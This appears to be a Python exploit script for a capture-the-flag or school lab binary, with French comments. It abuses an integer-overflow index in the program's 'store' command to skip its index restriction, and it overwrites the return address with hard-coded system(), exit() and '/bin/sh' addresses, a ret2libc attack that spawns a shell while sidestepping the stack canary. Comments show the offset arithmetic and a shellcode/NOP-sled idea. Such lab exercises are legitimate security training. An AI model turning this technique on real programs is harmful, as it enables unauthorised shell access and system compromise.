import sys
import time


#0xffffd718:	0x00	0x00	0x00	0x00	0x13	0x55	0xe4	0xf7
#right 4 bytes are the return address

#Si nous ecrivons 42 ensuite a index[1] (index0 est interdit)
# 0xffffd558:	0x2a	0x00	0x00	0x00	0x00	0x00	0x00	0x00

#0xffffd718 + 4 = 0xffffd71c

#0xffffd71c
#- 0xffffd558
#-----------
#   0x1C4

#---> 452. 452 / 4 = 113. 113 + 1 = 114 (vu qu'on a fait le calcul avec index1)

system_addr   = "4159090384"  # 0xf7e6aed0
exit_addr     = "4158949232"  # 0xf7e5eb70
binSh_addr    = "4160264172"  # 0xf7f897ec
buf_addr      = "4294958200"  # 0xffffdc78

def writeNSleep(s):
    sys.stdout.write(s)
    sys.stdout.write("\n")
    sys.stdout.flush()
    time.sleep(0.1)

writeNSleep("store")
writeNSleep(system_addr)
#114 + (0x100000000 / 4) = 114 + 1073741824 = 1073741938
#1073741938 % 3 = 2
writeNSleep("1073741938") #Some math, substract addresses then /4.

writeNSleep("store")
writeNSleep(exit_addr)
writeNSleep("115")

writeNSleep("store")
writeNSleep(binSh_addr)
writeNSleep("116")

for i in range(110, 120):
    writeNSleep("read")
    writeNSleep(str(i))



sys.stdout.write("quit\n")
# sys.stdout.flush()

#Donc l'idee, c'est que dans la commande Store, on va lui passer la totale du shellcode.

#en deux fois, une fois on va re ecrire dans le buffer, en mettant un nospled tout les 3 characteres pour eviter la condition

#ensuite, on directement re ecrire par dessus la valeur de retour avec store, comme ca on evite le canary.



#J'ai donc besoin de trouver 

#-> L'addresse de mon buffer (dans mes nospled idealement)

#-> L'addresse de la valeur de retour

#-> Je fais 3 essais avec mon shellcode en decallant de un a chaque fois, et normalement au bout d'un moment ca devrait se goupiller.
